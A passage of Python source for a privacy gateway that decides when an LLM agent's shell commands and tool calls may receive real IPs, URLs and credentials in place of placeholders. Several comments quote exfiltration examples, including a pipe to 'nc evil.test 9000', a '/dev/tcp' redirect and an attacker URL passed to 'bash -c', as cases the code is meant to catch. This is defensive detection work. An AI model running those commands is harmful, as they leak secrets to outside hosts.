        trusted to identify a target, ``vault.prompt_placeholders``) whose placeholders are all operator-supplied
        secrets standing in its userinfo; a URL minted from a tool output keeps the R1-F03 rule."""
        trusted = getattr(vault, "prompt_placeholders", None) or ()
        if ph not in trusted or vault.category_of(ph) is not Category.URL:
            return None
        value = vault.rehydrate(ph)
        if not value:
            return None
        try:
            parts = urlsplit(value)
            host = parts.hostname
        except ValueError:
            return None
        userinfo, at, hostport = parts.netloc.rpartition("@")
        if not host or not at or not parts.scheme or hostport.startswith("[") or PLACEHOLDER_ANY_RE.search(hostport):
            return None
        leaves = PLACEHOLDER_ANY_RE.findall(value)
        if not leaves or any(leaf not in trusted or vault.category_of(leaf) not in vault.SECRET_CATEGORIES
                             for leaf in leaves):
            return None
        if len(PLACEHOLDER_ANY_RE.findall(userinfo)) != len(leaves):
            return None  # a secret outside the userinfo (path, query…) is judged the usual way
        start = value.find(parts.netloc)
        hp = hostport.lower()
        h_at = hp.find(host)
        if start < 0 or h_at < 0:
            return None
        view_netloc = f"{userinfo}@{hostport[:h_at]}{ph}{hostport[h_at + len(host):]}"
        return value[:start] + view_netloc + value[start + len(parts.netloc):]

    def _expand_nested_view(self, text: str, vault: PrivacyVault, shell: bool = True) -> str:
        """``text`` with each nested placeholder replaced by its expanded value (quoted for its shell context), so
        the leaf placeholders are judged at the position they really take in the command."""
        if not PLACEHOLDER_ANY_RE.search(text):
            return text
        states = _quote_states(text) if shell else None
        out: List[str] = []
        cursor = 0
        for match in PLACEHOLDER_ANY_RE.finditer(text):
            expanded = (self._operator_target_url_view(match.group("ph"), vault)
                        or self._nested_value(match.group("ph"), vault))
            if expanded is None:
                continue
            start, end = match.span()
            out.append(text[cursor:start])
            if states is not None:
                single, double = states[start]
                out.append(_quote_for_context(expanded, single, double))
            else:
                out.append(expanded)
            cursor = end
        out.append(text[cursor:])
        return "".join(out)

    def _analysis_view(self, command: str, vault: PrivacyVault) -> str:
        view = self._expand_nested_view(command, vault)
        view = _bind_path_loop_vars(view)
        return _lift_target_substitutions(view)

    @staticmethod
    def _resolve_nested(value: str, vault: PrivacyVault, held: Set[str], analysed: Set[str]) -> Optional[str]:
        """Restore the placeholders inside a nested value to the fixed point. A leaf is restored only when the
        analysis judged it (it appears in the analysed view) and did not hold it; a secret leaf only then. None when
        any leaf stays tokenized: the outer placeholder is then withheld whole."""
        for _ in range(9):
            phs = list(dict.fromkeys(PLACEHOLDER_ANY_RE.findall(value)))
            if not phs:
                return value
            reals: Dict[str, str] = {}
            for ph in phs:
                cat = vault.category_of(ph)
                if cat is None or ph in held:
                    return None
                secret = cat in vault.SECRET_CATEGORIES
                real = vault.rehydrate(ph, allow_secret=secret)
                if real is None:
                    return None
                intermediate = not secret and bool(PLACEHOLDER_ANY_RE.search(real))
                if not intermediate and ph not in analysed:
                    return None
                reals[ph] = real
            value = PLACEHOLDER_ANY_RE.sub(lambda m: reals[m.group("ph")], value)
        return None

    def _url_context_block_reason(self, value: str) -> Optional[str]:
        """Return a reason when a URL sends a placeholder to a third party."""
        for match in _HTTP_URL_RE.finditer(value):
            url = match.group(0)
            # R1-F03: seen the way it is restored (PLACEHOLDER_ANY_RE): a placeholder glued to a word character
            # (« http://host/user_USER_001/p ») was restored without ever being judged.
            if not PLACEHOLDER_ANY_RE.search(url):
                continue
            parts = urlsplit(url)
            host = (parts.hostname or "").upper()
            host_is_placeholder = bool(PLACEHOLDER_RE.fullmatch(host))
            if PLACEHOLDER_RE.search(parts.query) or PLACEHOLDER_RE.search(parts.fragment):
                return "placeholder embedded in a URL query/fragment (exfiltration vector)"
            if not host_is_placeholder:
                return "placeholder sent to a literal (non-target) URL host (exfiltration)"
        return None

    # ------------------------------------------------------------------ raw shell
    def process_command(
        self,
        command: str,
        vault: PrivacyVault,
        _depth: int = 0,
        enforce_exfil_policy: bool = True,
        policy: Optional[GatewayPolicy] = None,
    ) -> GatewayResult:
        """Turn an LLM-written command into a locally executable one.

        Under ``GatewayPolicy.DEGRADE`` (the default) this never returns BLOCK: a
        placeholder whose position is unsafe is left un-rehydrated, so the command
        runs and whatever reads it receives the token rather than the value.
        ``enforce_exfil_policy=False`` (PR #42's per-session override) relaxes the
        positional rules further, which only ever widens what gets rehydrated.
        """
        effective = policy or self.policy
        strict = effective is GatewayPolicy.STRICT

        placeholders = list(dict.fromkeys(PLACEHOLDER_ANY_RE.findall(command)))
        if not placeholders:
            # No sensitive tokens involved - pass through unchanged.
            return GatewayResult(GatewayDecision.ALLOW, command=command)

        withheld: Set[str] = set()
        notes: List[str] = []

        def hold(phs: Sequence[str], reason: str) -> Optional[GatewayResult]:
            """Withhold values (degrade) or refuse the command (strict)."""
            if strict:
                return self._block(reason, placeholders)
            targets = [p for p in phs if p not in withheld]
            if targets:
                withheld.update(targets)
                notes.append(f"{reason}: {', '.join(sorted(targets))} left tokenized")
            return None

        # A placeholder the vault never minted cannot be resolved. Passing it
        # through as literal text is harmless and lets the tool report the real
        # error, which the model can act on; refusing the command taught it
        # nothing and cost a step.
        unknown = [p for p in placeholders if vault.category_of(p) is None]
        if unknown:
            refused = hold(unknown, "placeholder(s) not issued this session")
            if refused is not None:
                return refused

        if vault.is_expired():
            refused = hold(placeholders, "session privacy vault expired")
            if refused is not None:
                return refused

        if _depth > 3:
            refused = hold(placeholders, "command nesting too deep to analyse")
            if refused is not None:
                return refused
            return self._rehydrate(command, placeholders, vault, withheld, notes, strict)

        segments = _split_pipeline(command)

        # A `bash -c '<inner>'` invocation is resolved by rehydrating <inner> on
        # its own and re-quoting the result as a single argument. Substituting
        # into the outer string instead would leave the value quoted for the
        # OUTER shell only, and the inner shell would then re-parse a `|` or `;`
        # inside a rehydrated URL as an operator.
        if len(segments) == 1 and _depth <= 3:
            wrapper = _shell_wrapper_parts(segments[0])
            if wrapper is not None:
                argv, idx = wrapper
                inner = self.process_command(
                    argv[idx + 1], vault, _depth=_depth + 1,
                    enforce_exfil_policy=enforce_exfil_policy, policy=effective,
                )
                if inner.blocked:
                    return inner
                rebuilt = " ".join(argv[:idx + 1]) + " " + shlex.quote(inner.command or "")
                return GatewayResult(
                    GatewayDecision.ALLOW, command=rebuilt, placeholders=placeholders,
                    withheld=inner.withheld, notes=inner.notes,
                )

        # X6: the rules judge the analysis view (nested values expanded, loop paths bound, target-bound
        # substitutions lifted); the command that runs is still rebuilt from the model's own text.
        view = self._analysis_view(command, vault)
        analysed = set(PLACEHOLDER_ANY_RE.findall(view))
        unknown_leaves = [p for p in analysed if vault.category_of(p) is None and p not in withheld]
        if unknown_leaves:
            refused = hold(unknown_leaves, "placeholder(s) not issued this session")
            if refused is not None:
                return refused
        segments = _split_pipeline(view)

        # A pipeline moves data between its commands, so a placeholder held by
        # one segment reaches the sink in another: `echo IP_PRIVATE_001 | nc
        # evil.test 9000` is an exfiltration even though neither half looks like
        # one on its own. If any segment sends data somewhere that is not the
        # protected target, nothing in the whole line is resolved.
        if enforce_exfil_policy and len(segments) > 1 and self._pipeline_leaves_target(segments):
            refused = hold(placeholders, "pipeline ends at a destination that is not the protected target")
            if refused is not None:
                return refused

        # Analyse every command in the pipeline, not just the first one.
        for segment in segments:
            refused = self._analyse_segment(
                segment, vault, enforce_exfil_policy, _depth, effective, placeholders, hold,
            )
            if refused is not None:
                return refused

        return self._rehydrate(command, placeholders, vault, withheld, notes, strict, analysed=analysed)

    def _pipeline_leaves_target(self, segments: Sequence[str]) -> bool:
        """True when any command in the pipeline sends data off the target path."""
        for segment in segments:
            if _NET_REDIRECT_RE.search(segment):
                return True
            try:
                argv = _command_argv(segment)
            except ValueError:
                return True  # cannot prove it is safe
            if not argv:
                continue
            tool = os.path.basename(argv[0])
            if tool in _NET_SINKS:
                if tool in {"curl", "wget"}:
                    # a literal URL anywhere but in a request-header value (X6: `-H "Origin: http://evil.com"`)
                    if _http_literal_destinations(tool, argv, segment):
                        return True
                    continue
                dest = _destination_arg(argv)
                if dest is None or not _host_part_is_placeholder(dest):
                    return True
        return False

    def _analyse_segment(
        self,
        segment: str,
        vault: PrivacyVault,
        enforce_exfil_policy: bool,
        _depth: int,
        policy: GatewayPolicy,
        placeholders: Sequence[str],
        hold,
        _unwrap: bool = True,
    ) -> Optional[GatewayResult]:
        """Apply the positional rules to one command of a pipeline.

        Returns a BLOCK result under the strict policy, otherwise None after
        recording any withheld placeholders through ``hold``. ``_unwrap=False``
        judges the segment as written (no keyword / ``VAR=`` / ``timeout``
        stripping), the way every segment was judged before X6.
        """
        seg_phs = list(dict.fromkeys(PLACEHOLDER_ANY_RE.findall(segment)))
        if not seg_phs:
            return None
        try:
            argv = _command_argv(segment) if _unwrap else shlex.split(segment)
        except ValueError:
            # Unparseable: we cannot prove any position here is safe, so nothing
            # in this segment is resolved. The command still runs, carrying the
            # tokens.
            return hold(seg_phs, "command could not be parsed safely")
        if not argv:
            return None

        tool = os.path.basename(argv[0])

        # 1) Shell wrappers: analyse the inner command with the same rules. The
        #    single-command case is rebuilt by process_command; here we only
        #    carry the inner verdict up for a wrapper inside a larger pipeline.
        if tool in _SHELL_WRAPPERS and "-c" in argv:
            idx = argv.index("-c")
            if idx + 1 >= len(argv):
                return hold(seg_phs, "malformed shell -c invocation")
            inner = self.process_command(
                argv[idx + 1], vault, _depth=_depth + 1,
                enforce_exfil_policy=enforce_exfil_policy, policy=policy,
            )
            if inner.blocked:
                return inner
            if inner.withheld:
                return hold(inner.withheld, "unsafe position inside a nested shell command")
            # AN-02: behind a stripped wrapper (`nohup`, `timeout N`, `time`, `VAR=x`…), a placeholder OUTSIDE the
            # script (`bash -c '…"$1"…' _ http://evil/IP_PRIVATE_001`) lands where the inner analysis cannot see it.
            # Such a segment is also judged as written, by the same rules as before X6: the positional arguments keep
            # every guarantee they had (left tokenized, BLOCK in strict), the script keeps the X6 analysis.
            raw = shlex.split(segment)
            script_at = next((k for k in range(1, len(raw)) if raw[k - 1] == "-c" and raw[k] == argv[idx + 1]), -1)
            # R1-F01: the stripped prefix is context too. A « VAR=value » naming a literal destination (`http_proxy=
            # http://host:3128 sh -c '<script>'`) reroutes every request of the script: same rule as the direct form
            # (`http_proxy=http://host:3128 curl …` is not target-bound), nothing in the segment is resolved.
            if enforce_exfil_policy and raw[0] != argv[0]:
                shell_at = next((k for k, tok in enumerate(raw) if tok.lstrip("({") == argv[0]), 0)
                if any(_ASSIGNMENT_RE.match(tok) and _literal_urls(tok) for tok in raw[:shell_at]):
                    return hold(seg_phs, "shell wrapper behind an environment prefix naming a literal destination")
            if raw[0] != argv[0] and any(        # a prefix was stripped: the written head is not the shell
                    PLACEHOLDER_ANY_RE.search(tok) for k, tok in enumerate(raw) if k != script_at):
                return self._analyse_segment(segment, vault, enforce_exfil_policy, _depth, policy, placeholders,
                                             hold, _unwrap=False)
            # R1-F01: likewise for what the pre-X6 rules read on the whole segment and the script does not show: a
            # literal destination, a network redirection or a substitution written OUTSIDE the script (`nohup bash -c
            # '…' > /dev/tcp/host/port`, `timeout 5 bash -c 'export http_proxy=$1; …' _ http://host:3128`).
            outside = " ".join(tok for k, tok in enumerate(raw) if k != script_at)
            if raw[0] != argv[0] and (_literal_urls(outside) or _NET_REDIRECT_RE.search(outside)
                                      or _CMD_SUBST_RE.search(outside)):
                return self._analyse_segment(segment, vault, enforce_exfil_policy, _depth, policy, placeholders,
                                             hold, _unwrap=False)
            return None

        if enforce_exfil_policy:
            # 2) Genuine outbound channels. Each hands the value to something we
            #    do not control and, unlike stdout, there is no sanitizer between
            #    it and the outside world.

            # 2a) Network redirection / process substitution.
            if _NET_REDIRECT_RE.search(segment):
                refused = hold(seg_phs, "network redirect / process substitution")
                if refused is not None:
                    return refused

            # 2b) Command substitution: we cannot see where the expansion lands.
            if _CMD_SUBST_RE.search(segment):
                refused = hold(seg_phs, "value inside a command substitution (destination unknown)")
                if refused is not None:
                    return refused

            # 2c) Per-token URL analysis (the classic exfil vector).
            for tok in argv:
                reason = self._url_context_block_reason(tok)
                if reason is not None:
                    refused = hold(PLACEHOLDER_ANY_RE.findall(tok), reason)
                    if refused is not None:
                        return refused

            # 2d) HTTP clients. A request that can only reach the protected target
            #     may carry its placeholders anywhere (login bodies, headers); one
            #     with a literal destination or a reroute option (proxy, resolve,
            #     config file...) carries none of them: body, headers, cookies and
            #     user all travel to that third party.
            if tool in _HTTP_CLIENTS:
                if _http_target_bound(tool, argv, segment):
                    pass
                else:
                    refused = hold(seg_phs, "HTTP request not bound to the protected target (literal destination or reroute option)")
                    if refused is not None:
                        return refused
            # 2d') Outbound request bodies of other tools sharing curl's flags.
            for i, tok in enumerate(argv):
                if tool in _HTTP_CLIENTS:
                    break
                if tok in _OUTBOUND_DATA_FLAGS:
                    in_body = PLACEHOLDER_ANY_RE.findall(argv[i + 1] if i + 1 < len(argv) else "")
                elif "=" in tok and tok.split("=", 1)[0] in _OUTBOUND_DATA_FLAGS:
                    in_body = PLACEHOLDER_ANY_RE.findall(tok)
                else:
                    continue
                if in_body:
                    refused = hold(in_body, "value placed in an outbound request body/upload")
                    if refused is not None:
                        return refused

            # 2e) Bare network sinks (nc/telnet/ssh/...): the destination must be
            #     the target itself, never a literal third party. `ssh
            #     admin@IP_PRIVATE_001` and `scp f user@IP_001:/tmp` are ordinary
            #     lateral movement; the old check compared the *whole* argument
            #     against a placeholder, so a user@ prefix, a port flag value or a
            #     path suffix all read as a third-party destination and refused
            #     the command.
            if tool in _NET_SINKS and tool not in {"curl", "wget"}:
                dest = _destination_arg(argv)
                if dest is not None and not _host_part_is_placeholder(dest):
                    refused = hold(seg_phs, f"'{tool}' destination is not the protected target")
                    if refused is not None:
                        return refused

        # 3) Credentials. A secret is never restored into a command that merely
        #    prints it, nor into one whose destination is not the protected
        #    target. Everywhere else it may be injected locally so credentialed
        #    testing works without the model ever holding the secret (issue #40,
        #    "restricted local credential injection path").
        creds = [p for p in seg_phs if vault.category_of(p) in vault.SECRET_CATEGORIES]
        if creds and cred_injection_enabled() and _writes_key_file(tool, argv, segment, creds, vault):
            # cycle 3: a private key is USED through a file (``ssh -i``). ``printf '%s\n' CRED_007 > /tmp/k`` writes
            # the exact key bytes to a sandbox file and prints nothing; reading the file back is re-tokenized to the
            # same placeholder. Only a key, only echo/printf, only stdout redirected to a plain file.
            creds = []
        if creds:
            reason = self._cred_refusal_reason(tool, argv, segment, seg_phs)
            if reason is not None:
                refused = hold(creds, reason)
                if refused is not None:
                    return refused
        return None

    def _cred_refusal_reason(
        self, tool: str, argv: Sequence[str], segment: str, seg_phs: Sequence[str]
    ) -> Optional[str]:
        """Why this segment must not receive a real credential, or None if it may."""
        if not cred_injection_enabled():
            return "credential injection disabled (DARKMOON_PRIVACY_CRED_INJECT=0)"
        if tool in _CRED_UNSAFE_SINKS:
            return f"secret not restored into '{tool}'"
        # The credential may only travel to the protected target, so the segment
        # has to name that target through a placeholder and must not carry a
        # literal external destination alongside it.
        if tool in _HTTP_CLIENTS:
            if not _http_target_bound(tool, argv, segment):
                return "secret in an HTTP request not bound to the protected target"
        for match in _HTTP_URL_RE.finditer(segment):
            host = (urlsplit(match.group(0)).hostname or "").upper()
            if not PLACEHOLDER_RE.fullmatch(host):
                return "secret alongside a literal (non-target) destination"
        if tool in _NET_SINKS and tool not in _HTTP_CLIENTS:
            dest = _destination_arg(argv)
            if dest is not None and not _host_part_is_placeholder(dest):
                return "secret alongside a literal (non-target) destination"
        non_cred = [p for p in seg_phs if not p.startswith("CRED_")]
        if not non_cred:
            return "secret used without a protected target in the same command"
        return None

    def _rehydrate(
        self,
        command: str,
        placeholders: Sequence[str],
        vault: PrivacyVault,
        withheld: Optional[Set[str]] = None,
        notes: Optional[List[str]] = None,
        strict: bool = False,
        analysed: Optional[Set[str]] = None,
    ) -> GatewayResult:
        held: Set[str] = set(withheld or ())
        judged: Set[str] = set(analysed or ())
        note_list: List[str] = list(notes or ())
        real_map: Dict[str, str] = {}

        for ph in placeholders:
            if ph in held:
                continue
            cat = vault.category_of(ph)
            if cat is None:
                if strict:
                    return self._block(f"could not resolve placeholder {ph}", placeholders)
                held.add(ph)
                continue
            # Secrets reach this point only from a position `_cred_refusal_reason`
            # approved: a local execution path against the protected target.
            real = vault.rehydrate(ph, allow_secret=cat in vault.SECRET_CATEGORIES)
            if real is None:
                if strict:
                    return self._block(f"could not resolve placeholder {ph}", placeholders)
                held.add(ph)
                note_list.append(f"could not resolve {ph}: left tokenized")
                continue
            if cat not in vault.SECRET_CATEGORIES and PLACEHOLDER_ANY_RE.search(real):
                # X6: a value holding placeholders is restored to the fixed point, each leaf under the verdict the
                # analysis gave it at its real position; if any leaf stays tokenized, so does the whole value.
                # R1-F03 (AN-03): a URL that names placeholders on a LITERAL host (minted from a tool output, e.g.
                # « http://evil.example/user_USER_001/p ») is never assembled, whatever command carries it — the
                # rule the vault applies at rest; the positional rules do not see every position (`bash -c '…"$1"'
                # _ URL_002 | cat`, relaxed policy). Intermediate levels are expanded first (URL_003 → URL_002/x).
                # D-RC6-1: the operator's own target URL (credentials in its userinfo) is bound to its declared host.
                leaves = self._nested_value(ph, vault) or real
                bound = (self._operator_target_url_view(ph, vault) is not None
                         or vault._nesting_is_target_bound(leaves, cat))
                nested = None if (cat is Category.URL and not bound) \
                    else self._resolve_nested(real, vault, held, judged)
                if nested is None:
                    if strict:
                        return self._block(f"could not resolve the placeholders inside {ph}", placeholders)
                    held.add(ph)
                    note_list.append(f"value of {ph} holds a placeholder that stays tokenized: {ph} left tokenized")
                    continue
                real = nested
            real_map[ph] = real

        # A resolved value used to be *refused* when it carried a shell
        # metacharacter. It is now quoted for the exact context it lands in,
        # which is what that guard was actually trying to achieve.
        return GatewayResult(
            GatewayDecision.ALLOW,
            command=_substitute(command, real_map),
            placeholders=list(placeholders),
            withheld=sorted(held),
            notes=note_list,
        )

    # ------------------------------------------------------------- structured tool
    def process_tool_call(
        self,
        tool: str,
        args: Dict[str, object],
        rehydrate_fields: Sequence[str],
        vault: PrivacyVault,
        enforce_exfil_policy: bool = True,
        policy: Optional[GatewayPolicy] = None,
    ) -> GatewayResult:
        """Rehydrate only the whitelisted fields of a structured tool call.

        Everything not in ``rehydrate_fields`` is left as-is. Under DEGRADE a
        placeholder in a non-approved field is simply not resolved - the workflow
        receives the token - rather than failing the whole call.
        """
        effective = policy or self.policy
        strict = effective is GatewayPolicy.STRICT
        resolved: Dict[str, object] = {}
        seen: List[str] = []
        withheld: Set[str] = set()
        notes: List[str] = []
        allow = set(rehydrate_fields)

        def collect_placeholders(value: object) -> List[str]:
            if isinstance(value, str):
                return PLACEHOLDER_ANY_RE.findall(value)
            if isinstance(value, dict):
                found: List[str] = []
                for nested_key, nested_value in value.items():
                    found.extend(collect_placeholders(nested_key))
                    found.extend(collect_placeholders(nested_value))
                return found
            if isinstance(value, (list, tuple)):
                found = []
                for item in value:
                    found.extend(collect_placeholders(item))
                return found
            return []

        def resolve_value(value: object) -> Tuple[object, Optional[GatewayResult]]:
            if isinstance(value, str):
                phs = list(dict.fromkeys(PLACEHOLDER_ANY_RE.findall(value)))
                if not phs:
                    return value, None
                seen.extend(phs)
                unsafe: List[str] = []
                # X6: nested values are judged with their leaves at their real position
                view = self._expand_nested_view(value, vault, shell=False)
                view_phs = list(dict.fromkeys(PLACEHOLDER_ANY_RE.findall(view)))
                if enforce_exfil_policy:
                    reason = self._url_context_block_reason(view)
                    if reason is not None:
                        if strict:
                            return value, self._block(reason, phs)
                        unsafe = list(dict.fromkeys(phs + view_phs))
                        notes.append(f"{reason}: {', '.join(phs)} left tokenized")
                # A workflow parameter is not a shell command, so a credential in
                # one has no vetted local execution path: keep it tokenized.
                secrets = [p for p in view_phs if vault.category_of(p) in vault.SECRET_CATEGORIES]
                if secrets:
                    if strict:
                        return value, self._block(
                            f"secret value {secrets[0]} is never restored into a workflow parameter", phs
                        )
                    unsafe.extend(secrets)
                    notes.append(f"secret not restored into a workflow parameter: {', '.join(secrets)}")
                withheld.update(unsafe)
                result = self._rehydrate(value, phs, vault, set(withheld), notes, strict, analysed=set(view_phs))
                if result.blocked:
                    return value, result
                withheld.update(result.withheld)
                return result.command or value, None
            if isinstance(value, (list, tuple)):
                output = []
                for item in value:
                    resolved_item, error = resolve_value(item)
                    if error is not None:
                        return value, error
                    output.append(resolved_item)
                return (tuple(output) if isinstance(value, tuple) else output), None
            if isinstance(value, dict):
                output = {}
                for nested_key, nested_value in value.items():
                    resolved_key, error = resolve_value(nested_key)
                    if error is not None:
                        return value, error
                    resolved_value, error = resolve_value(nested_value)
                    if error is not None:
                        return value, error
                    output[resolved_key] = resolved_value
                return output, None
            return value, None

        for key, value in args.items():
            phs = collect_placeholders(value)
            if phs and key not in allow:
                reason = f"placeholder in non-approved field '{key}' (only {sorted(allow)} may be rehydrated)"
                if strict:
                    return self._block(reason, phs)
                withheld.update(phs)
                seen.extend(phs)
                notes.append(f"{reason}: left tokenized")
                resolved[key] = value
                continue
            if not phs:
                resolved[key] = value
                continue
            resolved_value, error = resolve_value(value)
            if error is not None:
                return error
            resolved[key] = resolved_value

        return GatewayResult(
            GatewayDecision.ALLOW,
            resolved=resolved,
            placeholders=list(dict.fromkeys(seen)),
            withheld=sorted(withheld),
            notes=notes,
        )

    def sanitize_result(self, value: Any, vault: PrivacyVault) -> Any:
        """Sanitize each string in a structured workflow result."""
        if isinstance(value, str):
            return self.sanitize_output(value, vault)
        if isinstance(value, list):
            return [self.sanitize_result(item, vault) for item in value]
        if isinstance(value, tuple):
            return tuple(self.sanitize_result(item, vault) for item in value)
        if isinstance(value, dict):
            out = {}
            for key, item in value.items():
                if isinstance(key, str) and isinstance(item, str) and item:
                    # A credential held as a mapping value ({"password": "..."}) has no
                    # "key=value" context of its own, so the credential pass would miss it:
                    # give it that context, then keep only the sanitized value.
                    probe = self.sanitize_output(f"{key}={item}", vault)
                    head = self.sanitize_output(key, vault) + "="
                    item_out = probe[len(head):] if probe.startswith(head) else self.sanitize_output(item, vault)
                else:
                    item_out = self.sanitize_result(item, vault)
                out[self.sanitize_result(key, vault)] = item_out
            return out
        return value

    # ------------------------------------------------------------------ output
    def sanitize_output(self, text: str, vault: PrivacyVault) -> str:
        """Re-tokenize any real value in tool output before the LLM sees it.

        Three passes: (1) credential detection, which has no regex category of
        its own and used to be missing entirely (issue #40); (2) pattern-based
        tokenization (catches new + known values, deterministically reusing
        existing placeholders); (3) a belt-and-braces replacement of any *known*
        real value that slipped past the patterns.

        This is the pass that makes the degrade policy safe: whatever a command
        printed, the model receives placeholders.
        """
        if not text:
            return text
        # Strip ANSI first: colour codes glue to values and defeat the \b-anchored
        # category patterns (a coloured IP/host would otherwise leak to the model).
        out = _ANSI_STRIP_RE.sub("", text)
        out = decode_proc_net_addresses(out)
        out = vault.register_credentials(out)
        out = vault.tokenize(out)
        # Belt-and-braces pass for values the patterns cannot match: only the
        # register-only categories (credentials/usernames) or categories not
        # covered by the regex pass. Skipping the pattern-covered categories
        # avoids decrypting every known value on large outputs (O(N) -> O(few)).
        regex_cats = set(vault.enabled_categories)
        for ph in vault.known_placeholders():
            cat = vault.category_of(ph)
            if cat in regex_cats:
                continue  # already handled deterministically by tokenize()
            real = vault.rehydrate(ph, allow_secret=True)  # local masking may touch secrets to hide them
            if not real or real not in out:
                continue
            if real.lower() in COMMON_CREDENTIAL_WORDS:
                continue  # « root », « postgres »: masked where a pattern found them, never hunted inside other words
            # ALWAYS a whole token, never a substring (round5-critique): « dev » never turns « developer » into
            # « CRED_001eloper », « 1000 » never turns port 10000 into « CRED_0010 » — placeholders glued to other
            # characters can never be rehydrated
            out = re.sub(r"(?<![\w])" + re.escape(real) + r"(?![\w])", ph, out)
        # v3 privacy audit: the rows of an already-tokenized private key re-printed WITHOUT its markers (``sed -n 5,9p``,
        # the middle of a key split over several commands) carry no BEGIN/END: hunt their base64 windows
        windows = vault.known_key_windows()
        if windows:
            out = mask_known_key_fragments(out, windows)
        return out
